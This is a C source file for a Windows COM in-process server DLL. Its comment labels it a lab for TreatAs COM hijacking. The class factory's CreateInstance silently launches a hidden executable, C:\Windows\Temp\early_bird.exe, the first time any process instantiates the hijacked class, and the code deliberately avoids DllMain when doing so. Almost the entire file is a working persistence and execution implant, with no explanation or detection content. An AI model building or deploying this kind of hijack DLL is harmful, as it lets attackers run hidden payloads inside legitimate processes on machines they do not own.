/* Lab TreatAs COM inproc — spawn from IClassFactory::CreateInstance, not DllMain. */
#include <windows.h>
#include <objbase.h>
#include <string.h>

/* {5E8C1A70-9B42-4D3E-A7F1-6C2D9E4B8A10} */
static const CLSID CLSID_TreatAsInproc = {
    0x5e8c1a70, 0x9b42, 0x4d3e,
    {0xa7, 0xf1, 0x6c, 0x2d, 0x9e, 0x4b, 0x8a, 0x10}
};

static LONG g_spawned;

typedef HRESULT (WINAPI *fn_QI)(void *, REFIID, void **);
typedef ULONG   (WINAPI *fn_AddRef)(void *);
typedef ULONG   (WINAPI *fn_Release)(void *);
typedef HRESULT (WINAPI *fn_CreateInstance)(void *, IUnknown *, REFIID, void **);
typedef HRESULT (WINAPI *fn_LockServer)(void *, BOOL);

typedef struct VUnk {
    fn_QI QueryInterface;
    fn_AddRef AddRef;
    fn_Release Release;
} VUnk;

typedef struct VFac {
    fn_QI QueryInterface;
    fn_AddRef AddRef;
    fn_Release Release;
    fn_CreateInstance CreateInstance;
    fn_LockServer LockServer;
} VFac;

typedef struct Dummy {
    VUnk *lpVtbl;
    LONG ref;
} Dummy;

typedef struct Factory {
    VFac *lpVtbl;
    LONG ref;
} Factory;

static void spawn_once(void)
{
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    char cmd[] = "C:\\Windows\\Temp\\early_bird.exe";

    if (InterlockedCompareExchange(&g_spawned, 1, 0) != 0)
        return;

    ZeroMemory(&si, sizeof(si));
    ZeroMemory(&pi, sizeof(pi));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    if (CreateProcessA(NULL, cmd, NULL, NULL, FALSE,
                       CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    }
}

static HRESULT WINAPI dummy_qi(void *this, REFIID riid, void **ppv)
{
    Dummy *d = (Dummy *)this;
    if (!ppv)
        return E_POINTER;
    *ppv = NULL;
    if (IsEqualIID(riid, &IID_IUnknown)) {
        InterlockedIncrement(&d->ref);
        *ppv = d;
        return S_OK;
    }
    return E_NOINTERFACE;
}

static ULONG WINAPI dummy_addref(void *this)
{
    Dummy *d = (Dummy *)this;
    return (ULONG)InterlockedIncrement(&d->ref);
}

static ULONG WINAPI dummy_release(void *this)
{
    Dummy *d = (Dummy *)this;
    LONG n = InterlockedDecrement(&d->ref);
    if (n == 0)
        HeapFree(GetProcessHeap(), 0, d);
    return (ULONG)n;
}

static VUnk g_dummy_vt = { dummy_qi, dummy_addref, dummy_release };

static HRESULT WINAPI fac_qi(void *this, REFIID riid, void **ppv)
{
    Factory *f = (Factory *)this;
    if (!ppv)
        return E_POINTER;
    *ppv = NULL;
    if (IsEqualIID(riid, &IID_IUnknown) || IsEqualIID(riid, &IID_IClassFactory)) {
        InterlockedIncrement(&f->ref);
        *ppv = f;
        return S_OK;
    }
    return E_NOINTERFACE;
}

static ULONG WINAPI fac_addref(void *this)
{
    Factory *f = (Factory *)this;
    return (ULONG)InterlockedIncrement(&f->ref);
}

static ULONG WINAPI fac_release(void *this)
{
    Factory *f = (Factory *)this;
    LONG n = InterlockedDecrement(&f->ref);
    if (n == 0)
        HeapFree(GetProcessHeap(), 0, f);
    return (ULONG)n;
}

static HRESULT WINAPI fac_create(void *this, IUnknown *outer, REFIID riid, void **ppv)
{
    Dummy *d;
    HRESULT hr;
    (void)this;
    if (outer)
        return CLASS_E_NOAGGREGATION;
    if (!ppv)
        return E_POINTER;
    *ppv = NULL;

    spawn_once();

    d = (Dummy *)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, sizeof(*d));
    if (!d)
        return E_OUTOFMEMORY;
    d->lpVtbl = &g_dummy_vt;
    d->ref = 1;
    hr = dummy_qi(d, riid, ppv);
    dummy_release(d);
    return hr;
}

static HRESULT WINAPI fac_lock(void *this, BOOL flock)
{
    (void)this;
    (void)flock;
    return S_OK;
}

static VFac g_fac_vt = { fac_qi, fac_addref, fac_release, fac_create, fac_lock };

BOOL WINAPI DllMain(HINSTANCE h, DWORD reason, LPVOID lp)
{
    (void)lp;
    if (reason == DLL_PROCESS_ATTACH)
        DisableThreadLibraryCalls(h);
    return TRUE;
}

HRESULT WINAPI DllGetClassObject(REFCLSID rclsid, REFIID riid, LPVOID *ppv)
{
    Factory *f;
    HRESULT hr;
    if (!ppv)
        return E_POINTER;
    *ppv = NULL;
    if (!IsEqualCLSID(rclsid, &CLSID_TreatAsInproc))
        return CLASS_E_CLASSNOTAVAILABLE;

    f = (Factory *)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, sizeof(*f));
    if (!f)
        return E_OUTOFMEMORY;
    f->lpVtbl = &g_fac_vt;
    f->ref = 1;
    hr = fac_qi(f, riid, ppv);
    fac_release(f);
    return hr;
}

HRESULT WINAPI DllCanUnloadNow(void)
{
    return S_FALSE;
}

HRESULT WINAPI DllRegisterServer(void)
{
    return S_OK;
}

HRESULT WINAPI DllUnregisterServer(void)
{
    return S_OK;
}
